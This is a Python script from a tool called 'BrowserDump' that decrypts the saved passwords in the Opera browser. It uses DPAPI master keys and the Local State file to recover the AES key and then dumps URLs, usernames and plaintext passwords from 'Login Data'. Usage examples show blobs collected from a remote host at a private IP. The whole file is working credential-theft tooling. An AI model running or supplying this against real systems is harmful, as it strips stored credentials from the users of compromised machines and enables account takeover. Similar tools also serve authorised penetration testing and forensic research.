#!/usr/bin/env python3
r"""
BrowserDump -- Opera password decryption (Login Data).

Opera uses the Chromium engine: Local State + DPAPI -> AES-256-GCM (v10/v11).

Blobs mode (downloaded via collect.py):
  python3 opera_extract.py -b blobs_192.168.1.50/alice -m masterkeys.mk
  python3 opera_extract.py -b blobs_192.168.1.50 --user alice -m masterkeys.mk

Manual mode (Local State + Login Data + key):
  python3 opera_extract.py -l "Local State" -d "Login Data" --dploot-key "{GUID}:hex"
  python3 opera_extract.py -l "Local State" -d "Login Data" -k 0xHEX_MASTERKEY
  python3 opera_extract.py -l "Local State" -d "Login Data" --key 64_HEX_AES_KEY

Dependencies: pycryptodome (pip install pycryptodome).
"""
from __future__ import annotations

import argparse
import sys
import tempfile
from pathlib import Path

from Cryptodome.Cipher import AES

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from lib.dpapi import (
    MK_LINE_RE, HAS_DPAPICK3,
    mk_lines_to_dict, dpapi_decrypt, extract_dpapi_blob,
    blob_guid_to_str, masterkey_guid_from_blob, parse_masterkeys_file,
    get_key_from_dploot_blob, get_key_from_impacket,
    BrowserDumpError, MasterKeyError, DPAPIError, ProfileError,
)
from lib.chromium import (
    decrypt_chromium_login,
    resolve_profile_root,
    get_aes_key_dploot_mkfile,
    masterkey_guid_from_local_state_blob,
    try_aes_key_impacket_fallback,
    process_chromium_login_db,
    resolve_aes_key_from_blobs,
)


# -- extract() API --

def extract(
    blobs_dir: str | Path,
    masterkeys_path: str | Path,
    user: str | None = None,
    verbose: bool = False,
    host: str = "",
) -> list[dict]:
    """Programmatic entry point: decrypt Opera passwords and return structured results.

    Args:
        blobs_dir: Path to blobs root (containing user dirs) or user profile dir.
        masterkeys_path: Path to USER master keys file ({GUID}:hex format).
        user: Optional user subdirectory name within blobs_dir.
        verbose: Print progress to stderr.
        host: Target host identifier (for metadata).

    Returns:
        List of dicts with keys: url, username, password, browser, version, host, user.
    """
    blobs_dir = Path(blobs_dir).resolve()
    masterkeys_path = Path(masterkeys_path).resolve()

    root = resolve_profile_root(blobs_dir, user)

    resolved_user = user or root.name
    aeskey, login_data_path = resolve_aes_key_from_blobs(
        root, masterkeys_path, verbose, browser_subdir="opera"
    )

    logins, _ = process_chromium_login_db(
        str(login_data_path), aeskey, verbose, browser="opera"
    )

    results: list[dict] = []
    for url, username, password, version in logins:
        results.append({
            "url": url,
            "username": username,
            "password": password,
            "browser": "opera",
            "version": version,
            "host": host,
            "user": resolved_user,
        })
    return results


def main() -> None:
    parser = argparse.ArgumentParser(
        description="BrowserDump -- Opera password decryption (Login Data)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("-b", "--blobs", metavar="DIR", help="User blobs directory (containing opera/) or blobs root + --user")
    parser.add_argument("--user", metavar="NAME", help="User subdirectory inside -b")
    parser.add_argument("-m", "--masterkeys", metavar="FILE", help="Master keys file (dploot masterkeys -outputfile)")
    parser.add_argument("-l", "--local-state", help="Path to Opera Local State")
    parser.add_argument("-d", "--login-data", help="Path to Opera Login Data")
    parser.add_argument("-k", "--masterkey", help="DPAPI master key hex (for impacket-dpapi)")
    parser.add_argument("--key", dest="key_hex", help="Ready AES key (64 hex chars = 32 bytes)")
    parser.add_argument("--dploot-key", help="{GUID}:hex string for dploot blob")
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    if args.blobs:
        if not args.masterkeys:
            parser.error("-b requires -m (master keys file)")
        root = Path(args.blobs).resolve()
        if args.user:
            root = root / args.user

        aeskey, login_data = resolve_aes_key_from_blobs(
            root, Path(args.masterkeys).resolve(), args.verbose,
            browser_subdir="opera",
        )
        logins, _ = process_chromium_login_db(
            str(login_data), aeskey, args.verbose, browser="opera"
        )

    else:
        if not args.local_state:
            parser.error("Specify -b with -m, or -l with a key (--key, --dploot-key, -k)")
        local_state = Path(args.local_state)
        login_data_path = args.login_data or str(local_state.parent / "Login Data")
        if not Path(login_data_path).exists():
            parser.error("Login Data not found: %s" % login_data_path)

        aeskey = None
        if args.key_hex:
            raw = args.key_hex.strip().replace(" ", "")
            if len(raw) < 64:
                parser.error("--key: need 64 hex characters (32 bytes)")
            aeskey = bytes.fromhex(raw[:64])
        elif args.dploot_key:
            blob = extract_dpapi_blob(str(local_state))
            with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tf:
                tf.write(blob)
                tmp = tf.name
            try:
                aeskey = get_key_from_dploot_blob(tmp, mk_key_line=args.dploot_key)
            finally:
                Path(tmp).unlink(missing_ok=True)
        elif args.masterkey:
            aeskey = get_key_from_impacket(str(local_state), args.masterkey)
        elif args.masterkeys:
            mk_lines = parse_masterkeys_file(Path(args.masterkeys).resolve())
            if HAS_DPAPICK3:
                mk_dict = mk_lines_to_dict(mk_lines)
                blob = extract_dpapi_blob(str(local_state))
                dec = dpapi_decrypt(blob, mk_dict)
                if dec and len(dec) >= 32:
                    aeskey = dec[:32]
            if aeskey is None:
                try:
                    aeskey = get_aes_key_dploot_mkfile(str(local_state), mk_lines, args.verbose)
                except (BrowserDumpError, SystemExit) as e:
                    if args.verbose:
                        print("[!] dploot blob: %s" % e, file=sys.stderr)
                    guid = masterkey_guid_from_local_state_blob(str(local_state))
                    aeskey = try_aes_key_impacket_fallback(
                        str(local_state), mk_lines, guid, args.verbose
                    )
                    if aeskey is None:
                        raise DPAPIError(
                            "Failed to decrypt the DPAPI blob from Local State. "
                            "Check the user's master keys."
                        )
        else:
            parser.error("A key is required: --key, --dploot-key, -k, or -m")

        logins, _ = process_chromium_login_db(
            login_data_path, aeskey, args.verbose, browser="opera"
        )

    print()
    print("  [*] Opera -- decrypted passwords")
    print("  [*] Total entries: %d" % len(logins))
    decrypted = sum(1 for _, _, p, _ in logins if p)
    print("  [*] Decrypted: %d" % decrypted)
    print()
    hdr = "  %-45s %-25s %s" % ("URL", "Login", "Password")
    print(hdr)
    print("  " + "-" * (len(hdr) - 2))
    for url, user, pwd, _ver in logins:
        u = url if len(url) <= 45 else url[:42] + "..."
        print("  %-45s %-25s %s" % (u, user, pwd))
    print()


if __name__ == "__main__":
    main()
